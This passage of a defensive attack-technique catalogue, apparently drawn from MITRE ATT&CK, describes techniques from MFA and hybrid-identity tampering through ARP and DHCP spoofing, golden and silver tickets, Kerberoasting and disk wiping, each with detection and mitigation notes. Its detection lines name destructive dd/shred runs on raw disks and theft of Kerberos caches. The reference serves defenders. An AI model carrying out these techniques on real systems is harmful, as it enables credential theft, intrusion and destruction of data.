- Password Policies: Ensure that AllowReversiblePasswordEncryption property is set to disabled unless there are application requirements.
Read more: https://attack.mitre.org/techniques/T1556/005

## T1556.006: Modify Authentication Process: Multi-Factor Authentication
names: t1556.006; multi-factor authentication
Tactic: defense impairment, persistence, credential access
Adversaries may disable or modify multi-factor authentication (MFA) mechanisms to enable persistent access to compromised accounts.
Once adversaries have gained access to a network by either compromising an account lacking MFA or by employing an MFA bypass method such as Multi-Factor Authentication Request Generation, adversaries may leverage their access to modify or completely disable MFA defenses. This can be accomplished by abusing legitimate features, such as excluding users from Azure AD Conditional Access Policies, registering a new yet vulnerable/adversary-controlled MFA method, or by manually patching MFA programs and configuration files to bypass expected functionality.
Detect: Detects PAM module modifications or removal of MFA hooks in /etc/pam.d/ configurations, correlated with successful authentications lacking MFA prompts.
Prevent:
- User Account Management: Ensure that proper policies are implemented to dictate the secure enrollment and deactivation of MFA for user accounts.
- Audit: Review MFA actions alongside authentication logs to ensure that MFA-based logins are functioning as intended.
- Multi-factor Authentication: Ensure that MFA and MFA policies and requirements are properly implemented for existing and deactivated or dormant accounts and devices.
Read more: https://attack.mitre.org/techniques/T1556/006

## T1556.007: Modify Authentication Process: Hybrid Identity
names: t1556.007; hybrid identity
Tactic: defense impairment, persistence, credential access
Adversaries may patch, modify, or otherwise backdoor cloud authentication processes that are tied to on-premises user identities in order to bypass typical authentication mechanisms, access credentials, and enable persistent access to accounts.
Many organizations maintain hybrid user and device identities that are shared between on-premises and cloud-based environments. These can be maintained in a number of ways. For example, Microsoft Entra ID includes three options for synchronizing identities between Active Directory and Entra ID:
* Password Hash Synchronization (PHS), in which a privileged on-premises account synchronizes user password hashes between Active Directory and Entra ID, allowing authentication to Entra ID to take place entirely in the cloud
Detect: Detects injection or tampering of DLLs in hybrid identity agents (e.g., AzureADConnectAuthenticationAgentService), registry or configuration changes tied to PTA/AD FS, and anomalous LSASS or AD FS module loads correlated with authentication anomalies.
Prevent:
- Multi-factor Authentication: Integrating multi-factor authentication (MFA) as part of organizational policy can greatly reduce the risk of an adversary gaining control of valid credentials that may be used for additional tactics such as initial access, lateral movement, and collecting information.
- Audit: Periodically review the hybrid identity solution in use for any discrepancies.
- Privileged Account Management: Limit on-premises accounts with access to the hybrid identity solution in place.
Read more: https://attack.mitre.org/techniques/T1556/007

## T1556.008: Modify Authentication Process: Network Provider DLL
names: t1556.008; network provider dll
Tactic: defense impairment, persistence, credential access
Adversaries may register malicious network provider dynamic link libraries (DLLs) to capture cleartext user credentials during the authentication process. Network provider DLLs allow Windows to interface with specific network protocols and can also support add-on credential management functions. During the logon process, Winlogon (the interactive logon module) sends credentials to the local mpnotify.exe process via RPC. The mpnotify.exe process then shares the credentials in cleartext with registered credential managers when notifying that a logon event is happening.
Adversaries can configure a malicious network provider DLL to receive credentials from mpnotify.exe. Once installed as a credential manager (via the Registry), a malicious DLL can receive and save credentials each time a user logs onto a Windows workstation or domain via the NPLogonNotify() function.
Detect: Detects registration of new or modified network provider DLLs via registry changes, anomalous file creation of DLLs in system directories, and suspicious process activity (mpnotify.exe interacting with non-standard DLLs).
Prevent:
- Restrict Registry Permissions: Restrict Registry permissions to disallow the modification of sensitive Registry keys such as HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\NetworkProvider\Order.
- Audit: Periodically review for new and unknown network provider DLLs within the Registry (HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\<NetworkProviderName>\NetworkProvider\ProviderPath).
- Operating System Configuration: Starting in Windows 11 22H2, the EnableMPRNotifications policy can be disabled through Group Policy or through a configuration service provider to prevent Winlogon from sending credentials to network providers.
Read more: https://attack.mitre.org/techniques/T1556/008

## T1556.009: Modify Authentication Process: Conditional Access Policies
names: t1556.009; conditional access policies
Tactic: defense impairment, persistence, credential access
Adversaries may disable or modify conditional access policies to enable persistent access to compromised accounts. Conditional access policies are additional verifications used by identity providers and identity and access management systems to determine whether a user should be granted access to a resource.
Detect: Detects modifications to IAM conditions or policies that alter authentication behavior, such as adding permissive trusted IPs, removing MFA requirements, or changing regional access restrictions.
Prevent:
- User Account Management: Limit permissions to modify conditional access policies to only those required.
Read more: https://attack.mitre.org/techniques/T1556/009

## T1557: Adversary-in-the-Middle
names: t1557; adversary-in-the-middle; man in the middle
Tactic: credential access, collection
Adversaries may attempt to position themselves between two or more networked devices using an adversary-in-the-middle (AiTM) technique to support follow-on behaviors such as Network Sniffing, Transmitted Data Manipulation, or replay attacks (Exploitation for Credential Access). By abusing features of common networking protocols that can determine the flow of network traffic (e.g. ARP, DNS, LLMNR, etc.), adversaries may force a device to communicate through an adversary controlled system so they can collect information or perform additional actions.
Detect: Detects unauthorized edits to /etc/hosts, /etc/resolv.conf, or suspicious ARP broadcasts.
Prevent:
- Filter Network Traffic: Use network appliances and host-based security software to block network traffic that is not necessary within the environment, such as legacy protocols that may be leveraged for AiTM conditions.
- Encrypt Sensitive Information: Ensure that all wired and/or wireless traffic is encrypted appropriately.
- Limit Access to Resource Over Network: Limit access to network infrastructure and resources that can be used to reshape traffic or otherwise produce AiTM conditions.
- Disable or Remove Feature or Program: Disable legacy network protocols that may be used to intercept network traffic if applicable, especially those that are not needed within an environment.
Read more: https://attack.mitre.org/techniques/T1557

## T1557.001: Adversary-in-the-Middle: Name Resolution Poisoning and SMB Relay
names: t1557.001; name resolution poisoning and smb relay
Tactic: credential access, collection
By responding to LLMNR/NBT-NS/mDNS network traffic, adversaries may spoof an authoritative source for name resolution to force communication with an adversary controlled system. This activity may be used to collect or relay authentication materials.
Link-Local Multicast Name Resolution (LLMNR) and NetBIOS Name Service (NBT-NS) are Microsoft Windows components that serve as alternate methods of host identification. LLMNR is based upon the Domain Name System (DNS) format and allows hosts on the same local link to perform name resolution for other hosts. NBT-NS identifies systems on a local network by their NetBIOS name.
Detect: Detects anomalous network traffic on UDP 5355 (LLMNR) and UDP 137 (NBT-NS) combined with unauthorized SMB relay attempts, registry modifications re-enabling multicast name resolution, or suspicious service creation indicative of adversary-in-the-middle credential interception.
Prevent:
- Disable or Remove Feature or Program: Disable LLMNR, mDNS, and NetBIOS in local computer security settings or by group policy if they are not needed within an environment.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that can identify traffic patterns indicative of AiTM activity can be used to mitigate activity at the network level.
- Network Segmentation: Network segmentation can be used to isolate infrastructure components that do not require broad network access.
- Filter Network Traffic: Use host-based security software to block LLMNR/NetBIOS/mDNS traffic.
Read more: https://attack.mitre.org/techniques/T1557/001

## T1557.002: Adversary-in-the-Middle: ARP Cache Poisoning
names: t1557.002; arp cache poisoning
Tactic: credential access, collection
Adversaries may poison Address Resolution Protocol (ARP) caches to position themselves between the communication of two or more networked devices. This activity may be used to enable follow-on behaviors such as Network Sniffing or Transmitted Data Manipulation.
The ARP protocol is used to resolve IPv4 addresses to link layer addresses, such as a media access control (MAC) address. Devices in a local network segment communicate with each other by using link layer addresses. If a networked device does not have the link layer address of a particular networked device, it may send out a broadcast ARP request to the local network to translate the IP address to a MAC address. The device with the associated IP address directly replies with its MAC address. The networked device that made the ARP request will then use as well as store that information in its ARP cache.
Detect: Detects suspicious gratuitous ARP responses or inconsistent IP-to-MAC mappings using auditd and packet capture.
Prevent:
- Encrypt Sensitive Information: Ensure that all wired and/or wireless traffic is encrypted appropriately.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that can identify traffic patterns indicative of AiTM activity can be used to mitigate activity at the network level.
- User Training: Train users to be suspicious about certificate errors.
- Disable or Remove Feature or Program: Consider disabling updating the ARP cache on gratuitous ARP replies.
Read more: https://attack.mitre.org/techniques/T1557/002

## T1557.003: Adversary-in-the-Middle: DHCP Spoofing
names: t1557.003; dhcp spoofing
Tactic: credential access, collection
Adversaries may redirect network traffic to adversary-owned systems by spoofing Dynamic Host Configuration Protocol (DHCP) traffic and acting as a malicious DHCP server on the victim network. By achieving the adversary-in-the-middle (AiTM) position, adversaries may collect network communications, including passed credentials, especially those sent over insecure, unencrypted protocols. This may also enable follow-on behaviors such as Network Sniffing or Transmitted Data Manipulation.
DHCP is based on a client-server model and has two functionalities: a protocol for providing network configuration settings from a DHCP server to a client and a mechanism for allocating network addresses to clients. The typical server-client interaction is as follows:
1. The client broadcasts a DISCOVER message.
2. The server responds with an OFFER message, which includes an available network address.
Detect: Detects rogue DHCP activity by monitoring syslog for dhclient messages assigning unauthorized DNS/gateway values.
Prevent:
- Filter Network Traffic: Consider filtering DHCP traffic on ports 67 and 68 to/from unknown or untrusted DHCP servers.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that can identify traffic patterns indicative of AiTM activity can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1557/003

## T1557.004: Adversary-in-the-Middle: Evil Twin
names: t1557.004; evil twin
Tactic: credential access, collection
Adversaries may host seemingly genuine Wi-Fi access points to deceive users into connecting to malicious networks as a way of supporting follow-on behaviors such as Network Sniffing, Transmitted Data Manipulation, or Input Capture.
By using a Service Set Identifier (SSID) of a legitimate Wi-Fi network, fraudulent Wi-Fi access points may trick devices or users into connecting to malicious Wi-Fi networks. Adversaries may provide a stronger signal strength or block access to Wi-Fi access points to coerce or entice victim devices into connecting to malicious networks. A Wi-Fi Pineapple – a network security auditing and penetration testing tool – may be deployed in Evil Twin attacks for ease of use and broader range. Custom certificates may be used in an attempt to intercept HTTPS traffic.
Detect: Detects rogue Wi-Fi access points broadcasting the same SSID as legitimate APs with stronger signal strength, unexpected MAC/BSSID values, or inconsistent encryption settings.
Prevent:
- Network Intrusion Prevention: Wireless intrusion prevention systems (WIPS) can identify traffic patterns indicative of adversary-in-the-middle activity and scan for evils twins and rogue access points.
- User Training: Train users to be suspicious about access points marked as “Open” or “Unsecure” as well as certificate errors.
Read more: https://attack.mitre.org/techniques/T1557/004

## T1558: Steal or Forge Kerberos Tickets
names: t1558; steal or forge kerberos tickets
Tactic: credential access
Adversaries may attempt to subvert Kerberos authentication by stealing or forging Kerberos tickets to enable Pass the Ticket. Kerberos is an authentication protocol widely used in modern Windows domain environments. In Kerberos environments, referred to as “realms”, there are three basic participants: client, service, and Key Distribution Center (KDC). Clients request access to a service and through the exchange of Kerberos tickets, originating from KDC, they are granted access after having successfully authenticated. The KDC is responsible for both authentication and ticket granting. Adversaries may attempt to abuse Kerberos by stealing tickets or forging tickets to enable unauthorized access.
On Windows, the built-in klist utility can be used to list and analyze cached Kerberos tickets.
Detect: Detects suspicious access to SSSD secrets database and Kerberos key material indicating ticket theft or replay attempts.
Prevent:
- Active Directory Configuration: For containing the impact of a previously generated golden ticket, reset the built-in KRBTGT account password twice, which will invalidate any existing golden tickets that have been created with the KRBTGT hash and other Kerberos tickets derived from it.
- Credential Access Protection: On Linux systems, protect resources with Security Enhanced Linux (SELinux) by defining entry points, process types, and file labels.
- Encrypt Sensitive Information: Enable AES Kerberos encryption (or another stronger encryption algorithm), rather than RC4, where possible.
- Password Policies: Ensure strong password length (ideally 25+ characters) and complexity for service accounts and that these passwords periodically expire.
Read more: https://attack.mitre.org/techniques/T1558

## T1558.001: Steal or Forge Kerberos Tickets: Golden Ticket
names: t1558.001; golden ticket
Tactic: credential access
Adversaries who have the KRBTGT account password hash may forge Kerberos ticket-granting tickets (TGT), also known as a golden ticket. Golden tickets enable adversaries to generate authentication material for any account in Active Directory.
Using a golden ticket, adversaries are then able to request ticket granting service (TGS) tickets, which enable access to specific resources. Golden tickets require adversaries to interact with the Key Distribution Center (KDC) in order to obtain TGS.
The KDC service runs all on domain controllers that are part of an Active Directory domain. KRBTGT is the Kerberos Key Distribution Center (KDC) service account and is responsible for encrypting and signing all Kerberos tickets. The KRBTGT password hash may be obtained using OS Credential Dumping and privileged access to a domain controller.
Detect: Detects forged Kerberos Golden Tickets by correlating anomalous Kerberos ticket lifetimes, unexpected encryption types (e.g., RC4 in modern domains), malformed fields in logon/logoff events, and TGS requests without preceding TGT requests.
Prevent:
- Privileged Account Management: Limit domain admin account permissions to domain controllers and limited servers.
- Active Directory Configuration: For containing the impact of a previously generated golden ticket, reset the built-in KRBTGT account password twice, which will invalidate any existing golden tickets that have been created with the KRBTGT hash and other Kerberos tickets derived from it.
Read more: https://attack.mitre.org/techniques/T1558/001

## T1558.002: Steal or Forge Kerberos Tickets: Silver Ticket
names: t1558.002; silver ticket
Tactic: credential access
Adversaries who have the password hash of a target service account (e.g. SharePoint, MSSQL) may forge Kerberos ticket granting service (TGS) tickets, also known as silver tickets. Kerberos TGS tickets are also known as service tickets.
Silver tickets are more limited in scope than golden tickets in that they only enable adversaries to access a particular resource (e.g. MSSQL) and the system that hosts the resource; however, unlike golden tickets, adversaries with the ability to forge silver tickets are able to create TGS tickets without interacting with the Key Distribution Center (KDC), potentially making detection more difficult.
Password hashes for target services may be obtained using OS Credential Dumping or Kerberoasting.
Detect: Detects forged Kerberos Silver Tickets by identifying anomalous Kerberos service ticket activity such as malformed fields in logon events, TGS requests without interaction with the KDC, and access attempts using service accounts outside expected hosts/resources.
Prevent:
- Password Policies: Ensure strong password length (ideally 25+ characters) and complexity for service accounts and that these passwords periodically expire.
- Privileged Account Management: Limit service accounts to minimal required privileges, including membership in privileged groups such as Domain Administrators.
- Encrypt Sensitive Information: Enable AES Kerberos encryption (or another stronger encryption algorithm), rather than RC4, where possible.
Read more: https://attack.mitre.org/techniques/T1558/002

## T1558.003: Steal or Forge Kerberos Tickets: Kerberoasting
names: t1558.003; kerberoasting
Tactic: credential access
Adversaries may abuse a valid Kerberos ticket-granting ticket (TGT) or sniff network traffic to obtain a ticket-granting service (TGS) ticket that may be vulnerable to Brute Force.
Service principal names (SPNs) are used to uniquely identify each instance of a Windows service. To enable authentication, Kerberos requires that SPNs be associated with at least one service logon account (an account specifically tasked with running a service).
Detect: Detects Kerberoasting attempts by monitoring for anomalous Kerberos TGS requests (Event ID 4769) with RC4 encryption (etype 0x17), accounts requesting an unusual number of service tickets in a short period, or service accounts targeted outside normal usage baselines.
Prevent:
- Password Policies: Ensure strong password length (ideally 25+ characters) and complexity for service accounts and that these passwords periodically expire.
- Encrypt Sensitive Information: Enable AES Kerberos encryption (or another stronger encryption algorithm), rather than RC4, where possible.
- Privileged Account Management: Limit service accounts to minimal required privileges, including membership in privileged groups such as Domain Administrators.
Read more: https://attack.mitre.org/techniques/T1558/003

## T1558.004: Steal or Forge Kerberos Tickets: AS-REP Roasting
names: t1558.004; as-rep roasting
Tactic: credential access
Adversaries may reveal credentials of accounts that have disabled Kerberos preauthentication by Password Cracking Kerberos messages.
Preauthentication offers protection against offline Password Cracking. When enabled, a user requesting access to a resource initiates communication with the Domain Controller (DC) by sending an Authentication Server Request (AS-REQ) message with a timestamp that is encrypted with the hash of their password. If and only if the DC is able to successfully decrypt the timestamp with the hash of the user’s password, it will then send an Authentication Server Response (AS-REP) message that contains the Ticket Granting Ticket (TGT) to the user. Part of the AS-REP message is signed with the user’s password.
Detect: Detects AS-REP roasting attempts by monitoring for Kerberos AS-REQ/AS-REP authentication patterns where preauthentication is disabled (Event ID 4768 with Pre-Auth Type 0).
Prevent:
- Audit: Kerberos preauthentication is enabled by default.
- Password Policies: Ensure strong password length (ideally 25+ characters) and complexity for service accounts and that these passwords periodically expire.
- Encrypt Sensitive Information: Enable AES Kerberos encryption (or another stronger encryption algorithm), rather than RC4, where possible.
Read more: https://attack.mitre.org/techniques/T1558/004

## T1558.005: Steal or Forge Kerberos Tickets: Ccache Files
names: t1558.005; ccache files
Tactic: credential access
Adversaries may attempt to steal Kerberos tickets stored in credential cache files (or ccache). These files are used for short term storage of a user's active session credentials. The ccache file is created upon user authentication and allows for access to multiple services without the user having to re-enter credentials.
The /etc/krb5.conf configuration file and the KRB5CCNAME environment variable are used to set the storage location for ccache entries. On Linux, credentials are typically stored in the /tmp directory with a naming format of krb5cc_%UID% or krb5.ccache. On macOS, ccache entries are stored by default in memory with an API:{uuid} naming scheme. Typically, users interact with ticket storage using kinit, which obtains a Ticket-Granting-Ticket (TGT) for the principal; klist, which lists obtained tickets currently held in the credentials cache; and other built-in binaries.
Detect: Detects unauthorized access, copying, or modification of Kerberos ccache files (krb5cc_%UID% or krb5.ccache) in /tmp or custom paths defined by KRB5CCNAME.
Prevent:
- Audit: Enable and perform audits or scans of systems, permissions, insecure software, insecure configurations, etc. to identify potential weaknesses.
- Credential Access Protection: Protect resources with Security Enhanced Linux (SELinux) by defining entry points, process types, and file labels.
Read more: https://attack.mitre.org/techniques/T1558/005

## T1559: Inter-Process Communication
names: t1559; inter-process communication
Tactic: execution
Adversaries may abuse inter-process communication (IPC) mechanisms for local code or command execution. IPC is typically used by processes to share data, communicate with each other, or synchronize execution. IPC is also commonly used to avoid situations such as deadlocks, which occur when processes are stuck in a cyclic waiting pattern.
Detect: Detects abuse of UNIX domain sockets, pipes, or message queues for unauthorized code execution.
Prevent:
- Disable or Remove Feature or Program: Registry keys specific to Microsoft Office feature control security can be set to disable automatic DDE/OLE execution.
- Software Configuration: Consider disabling embedded files in Office programs, such as OneNote, that do not work with Protected View.
- Application Isolation and Sandboxing: Ensure all COM alerts and Protected View are enabled.
- Privileged Account Management: Modify Registry settings (directly or using Dcomcnfg.exe) in HKEY_LOCAL_MACHINE\\SOFTWARE\\Classes\\AppID\\{AppID_GUID} associated with the process-wide security of individual COM applications.
Read more: https://attack.mitre.org/techniques/T1559

## T1559.001: Inter-Process Communication: Component Object Model
names: t1559.001; component object model
Tactic: execution
Adversaries may use the Windows Component Object Model (COM) for local code execution. COM is an inter-process communication (IPC) component of the native Windows application programming interface (API) that enables interaction between software objects, or executable code that implements one or more interfaces. Through COM, a client object can call methods of server objects, which are typically binary Dynamic Link Libraries (DLL) or executables (EXE). Remote COM execution is facilitated by Remote Services such as Distributed Component Object Model (DCOM).
Detect: Detects anomalous use of COM objects for execution, such as Office applications spawning scripting engines, enumeration of COM interfaces via registry queries, or processes loading atypical DLLs through COM activation.
Prevent:
- Privileged Account Management: Modify Registry settings (directly or using Dcomcnfg.exe) in HKEY_LOCAL_MACHINE\\SOFTWARE\\Classes\\AppID\\{AppID_GUID} associated with the process-wide security of individual COM applications.
- Application Isolation and Sandboxing: Ensure all COM alerts and Protected View are enabled.
Read more: https://attack.mitre.org/techniques/T1559/001

## T1559.002: Inter-Process Communication: Dynamic Data Exchange
names: t1559.002; dynamic data exchange
Tactic: execution
Adversaries may use Windows Dynamic Data Exchange (DDE) to execute arbitrary commands. DDE is a client-server protocol for one-time and/or continuous inter-process communication (IPC) between applications. Once a link is established, applications can autonomously exchange transactions consisting of strings, warm data links (notifications when a data item changes), hot data links (duplications of changes to a data item), and requests for command execution.
Object Linking and Embedding (OLE), or the ability to link data between documents, was originally implemented through DDE. Despite being superseded by Component Object Model, DDE may be enabled in Windows 10 and most of Microsoft Office 2016 via Registry keys.
Detect: Detects anomalous use of Dynamic Data Exchange (DDE) for code execution, such as Office applications (WINWORD.EXE, EXCEL.EXE) spawning command interpreters, or loading unusual modules through DDEAUTO/DDE formulas.
Prevent:
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent DDE attacks and spawning of child processes from Office programs.
- Application Isolation and Sandboxing: Ensure Protected View is enabled.
- Software Configuration: Consider disabling embedded files in Office programs, such as OneNote, that do not work with Protected View.
- Disable or Remove Feature or Program: Registry keys specific to Microsoft Office feature control security can be set to disable automatic DDE/OLE execution.
Read more: https://attack.mitre.org/techniques/T1559/002

## T1559.003: Inter-Process Communication: XPC Services
names: t1559.003; xpc services
Tactic: execution
Adversaries can provide malicious content to an XPC service daemon for local code execution. macOS uses XPC services for basic inter-process communication between various processes, such as between the XPC Service daemon and third-party application privileged helper tools. Applications can send messages to the XPC Service daemon, which runs as root, using the low-level XPC Service C API or the high level NSXPCConnection API in order to handle tasks that require elevated privileges (such as network connections). Applications are responsible for providing the protocol definition which serves as a blueprint of the XPC services. Developers typically use XPC Services to provide applications stability and privilege separation between the application client and the daemon.
Detect: Detects anomalous use of macOS XPC services for code execution.
Prevent:
- Application Developer Guidance: Enable the Hardened Runtime capability when developing applications.
Read more: https://attack.mitre.org/techniques/T1559/003

## T1560: Archive Collected Data
names: t1560; archive collected data
Tactic: collection
An adversary may compress and/or encrypt data that is collected prior to exfiltration. Compressing the data can help to obfuscate the collected data and minimize the amount of data sent over the network. Encryption can be used to hide information that is being exfiltrated from detection or make exfiltration less conspicuous upon inspection by a defender.
Both compression and encryption are done prior to exfiltration, and can be performed using a utility, 3rd party library, or custom method.
Detect: Detects adversarial archiving activity through invocation of utilities like tar, gzip, bzip2, or openssl used in non-administrative or unusual contexts.
Prevent:
- Audit: System scans can be performed to identify unauthorized archival utilities.
Read more: https://attack.mitre.org/techniques/T1560

## T1560.001: Archive Collected Data: Archive via Utility
names: t1560.001; archive via utility
Tactic: collection
Adversaries may use utilities to compress and/or encrypt collected data prior to exfiltration. Many utilities include functionalities to compress, encrypt, or otherwise package data into a format that is easier/more secure to transport.
Adversaries may abuse various utilities to compress or encrypt data before exfiltration. Some third party utilities may be preinstalled, such as tar on Linux and macOS or zip on Windows systems.
On Windows, diantz or makecab may be used to package collected files into a cabinet (.cab) file. diantz may also be used to download and compress files from remote locations (i.e. Remote Data Staging). xcopy on Windows can copy files and directories with a variety of options. Additionally, adversaries may use certutil to Base64 encode collected data before exfiltration.
Detect: Detects execution of archiving utilities (tar, gzip, bzip2, xz, zip, openssl) followed by suspicious archive file creation.
Prevent:
- Audit: System scans can be performed to identify unauthorized archival utilities.
Read more: https://attack.mitre.org/techniques/T1560/001

## T1560.002: Archive Collected Data: Archive via Library
names: t1560.002; archive via library
Tactic: collection
An adversary may compress or encrypt data that is collected prior to exfiltration using 3rd party libraries. Many libraries exist that can archive data, including Python rarfile, libzip, and zlib. Most libraries include functionality to encrypt and/or compress data.
Some archival libraries are preinstalled on systems, such as bzip2 on macOS and Linux, and zip on Windows. Note that the libraries are different from the utilities. The libraries can be linked against when compiling, while the utilities require spawning a subshell, or a similar execution mechanism.
Detect: Detects adversarial archiving by scripts or binaries calling compression libraries (libzip, zlib, bzip2).
Read more: https://attack.mitre.org/techniques/T1560/002

## T1560.003: Archive Collected Data: Archive via Custom Method
names: t1560.003; archive via custom method
Tactic: collection
An adversary may compress or encrypt data that is collected prior to exfiltration using a custom method. Adversaries may choose to use custom archival methods, such as encryption with XOR or stream ciphers implemented with no external library or utility references. Custom implementations of well-known compression algorithms have also been used.
Detect: Detects custom archive routines by correlating script execution (Python, Perl, Bash) with creation of high-entropy files in temporary or user directories.
Read more: https://attack.mitre.org/techniques/T1560/003

## T1561: Disk Wipe
names: t1561; disk wipe
Tactic: impact
Adversaries may wipe or corrupt raw disk data on specific systems or in large numbers in a network to interrupt availability to system and network resources. With direct write access to a disk, adversaries may attempt to overwrite portions of disk data. Adversaries may opt to wipe arbitrary portions of disk data and/or wipe disk structures like the master boot record (MBR). A complete wipe of all disk sectors may be attempted.
To maximize impact on the target organization in operations where network-wide availability interruption is the goal, malware used for wiping disks may have worm-like features to propagate across a network by leveraging additional techniques like Valid Accounts, OS Credential Dumping, and SMB/Windows Admin Shares.
On network devices, adversaries may wipe configuration files and other data from the device using Network Device CLI commands such as erase.
Detect: Processes invoking destructive commands (dd, shred, wipe) with raw device targets (e.g., /dev/sda, /dev/nvme0n1).
Prevent:
- Data Backup: Consider implementing IT disaster recovery plans that contain procedures for taking regular data backups that can be used to restore organizational data.
Read more: https://attack.mitre.org/techniques/T1561

## T1561.001: Disk Wipe: Disk Content Wipe
names: t1561.001; disk content wipe
Tactic: impact
Adversaries may erase the contents of storage devices on specific systems or in large numbers in a network to interrupt availability to system and network resources.
Adversaries may partially or completely overwrite the contents of a storage device rendering the data irrecoverable through the storage interface. Instead of wiping specific disk structures or files, adversaries with destructive intent may wipe arbitrary portions of disk content. To wipe disk content, adversaries may acquire direct access to the hard drive in order to overwrite arbitrarily sized portions of disk with random data. Adversaries have also been observed leveraging third-party drivers like RawDisk to directly access disk content. This behavior is distinct from Data Destruction because sections of the disk are erased instead of individual files.
Detect: Execution of destructive utilities (dd, shred, wipe) targeting block devices, or processes invoking syscalls to directly overwrite /dev/sd* or /dev/nvme* partitions.
Prevent:
- Data Backup: Consider implementing IT disaster recovery plans that contain procedures for taking regular data backups that can be used to restore organizational data.
Read more: https://attack.mitre.org/techniques/T1561/001

## T1561.002: Disk Wipe: Disk Structure Wipe
names: t1561.002; disk structure wipe
Tactic: impact
Adversaries may corrupt or wipe the disk data structures on a hard drive necessary to boot a system; targeting specific critical systems or in large numbers in a network to interrupt availability to system and network resources.
Adversaries may attempt to render the system unable to boot by overwriting critical data located in structures such as the master boot record (MBR) or partition table. The data contained in disk structures may include the initial executable code for loading an operating system or the location of the file system partitions on disk. If this information is not present, the computer will not be able to load an operating system during the boot process, leaving the computer unavailable. Disk Structure Wipe may be performed in isolation, or along with Disk Content Wipe if all sectors of a disk are wiped.
Detect: Execution of utilities (dd, hdparm, sgdisk) or custom binaries attempting to overwrite disk boot structures (/dev/sda MBR sector or partition tables).
Prevent:
- Data Backup: Consider implementing IT disaster recovery plans that contain procedures for taking regular data backups that can be used to restore organizational data.
Read more: https://attack.mitre.org/techniques/T1561/002

## T1563: Remote Service Session Hijacking
names: t1563; remote service session hijacking
Tactic: lateral movement
Adversaries may take control of preexisting sessions with remote services to move laterally in an environment. Users may use valid credentials to log into a service specifically designed to accept remote connections, such as telnet, SSH, and RDP. When a user logs into a service, a session will be established that will allow them to maintain a continuous interaction with that service.
Adversaries may commandeer these sessions to carry out actions on remote systems. Remote Service Session Hijacking differs from use of Remote Services because it hijacks an existing session rather than creating a new session using Valid Accounts.
Detect: Detection of SSH/Telnet session hijacking via discrepancies between authentication logs and active session tables.
Prevent:
- Network Segmentation: Enable firewall rules to block unnecessary traffic between network security zones within a network.
- Disable or Remove Feature or Program: Disable the remote service (ex: SSH, RDP, etc.) if it is unnecessary.
- Password Policies: Set and enforce secure password policies for accounts.
- User Account Management: Limit remote user permissions if remote access is necessary.
Read more: https://attack.mitre.org/techniques/T1563

## T1563.001: Remote Service Session Hijacking: SSH Hijacking
names: t1563.001; ssh hijacking
Tactic: lateral movement
Adversaries may hijack a legitimate user's SSH session to move laterally within an environment. Secure Shell (SSH) is a standard means of remote access on Linux and macOS systems. It allows a user to connect to another system via an encrypted tunnel, commonly authenticating through a password, certificate or the use of an asymmetric encryption key pair.
In order to move laterally from a compromised host, adversaries may take advantage of trust relationships established with other systems via public key authentication in active SSH sessions by hijacking an existing connection to another system. This may occur through compromising the SSH agent itself or by having access to the agent's socket. If an adversary is able to obtain root access, then hijacking SSH sessions is likely trivial.
Detect: Suspicious reuse of SSH agent sockets across multiple users or processes, anomalous access to ~/.ssh/ or /tmp/ssh-* sockets, and abnormal patterns of lateral movement via SSH without new authentication events.
Prevent:
- Restrict File and Directory Permissions: Ensure proper file permissions are set and harden system to prevent root privilege escalation opportunities.
- Disable or Remove Feature or Program: Ensure that agent forwarding is disabled on systems that do not explicitly require this feature to prevent misuse.
- Password Policies: Ensure SSH key pairs have strong passwords and refrain from using key-store technologies such as ssh-agent unless they are properly protected.
- Privileged Account Management: Do not allow remote access via SSH as root or other privileged accounts.
Read more: https://attack.mitre.org/techniques/T1563/001

## T1563.002: Remote Service Session Hijacking: RDP Hijacking
names: t1563.002; rdp hijacking
Tactic: lateral movement
Adversaries may hijack a legitimate user’s remote desktop session to move laterally within an environment. Remote desktop is a common feature in operating systems. It allows a user to log into an interactive session with a system desktop graphical user interface on a remote system. Microsoft refers to its implementation of the Remote Desktop Protocol (RDP) as Remote Desktop Services (RDS).
Detect: Detection of suspicious use of tscon.exe or equivalent methods to hijack legitimate RDP sessions.
Prevent:
- Limit Access to Resource Over Network: Use remote desktop gateways.
- Network Segmentation: Enable firewall rules to block RDP traffic between network security zones within a network.
- Operating System Configuration: Change GPOs to define shorter timeouts sessions and maximum amount of time any single session can be active.
- User Account Management: Limit remote user permissions if remote access is necessary.
Read more: https://attack.mitre.org/techniques/T1563/002

## T1564: Hide Artifacts
names: t1564; hide artifacts
Tactic: stealth
Adversaries may attempt to hide artifacts associated with their behaviors to evade detection. Operating systems may have features to hide various artifacts, such as important system files and administrative task execution, to avoid disrupting user work environments and prevent users from changing files or features on the system. Adversaries may abuse these features to hide artifacts such as files, directories, user accounts, or other system activity to evade detection.
Adversaries may also attempt to hide artifacts associated with malicious behavior by creating computing regions that are isolated from common security instrumentation, such as through the use of virtualization technology.
Detect: Hidden file creation using leading '.' or file attribute changes with chattr (immutable/hidden flags).
Prevent:
- Limit Software Installation: Restrict the installation of software that may be abused to create hidden desktops, such as hVNC, to user groups that require it.
- Application Developer Guidance: Application developers should consider limiting the requirements for custom or otherwise difficult to manage file/folder exclusions.
- Audit: Periodically audit virtual machines for abnormalities.
- Antivirus/Antimalware: Review and audit file/folder exclusions, and limit scope of exclusions to only what is required where possible.
Read more: https://attack.mitre.org/techniques/T1564

## T1564.001: Hide Artifacts: Hidden Files and Directories
names: t1564.001; hidden files and directories
Tactic: stealth
Adversaries may set files and directories to be hidden to evade detection mechanisms. To prevent normal users from accidentally changing special files on a system, most operating systems have the concept of a ‘hidden’ file. These files don’t show up when a user browses the file system with a GUI or when using normal commands on the command line. Users must explicitly ask to show the hidden files either via a series of Graphical User Interface (GUI) prompts or with command line switches (dir /a for Windows and ls –a for Linux and macOS).
Detect: Creation of files or directories with a leading '.' in privileged directories (/etc, /var, /usr/bin).
Read more: https://attack.mitre.org/techniques/T1564/001

## T1564.002: Hide Artifacts: Hidden Users
names: t1564.002; hidden users
Tactic: stealth
Adversaries may use hidden users to hide the presence of user accounts they create or modify. Administrators may want to hide users when there are many user accounts on a given system or if they want to hide their administrative or other management accounts from other users.
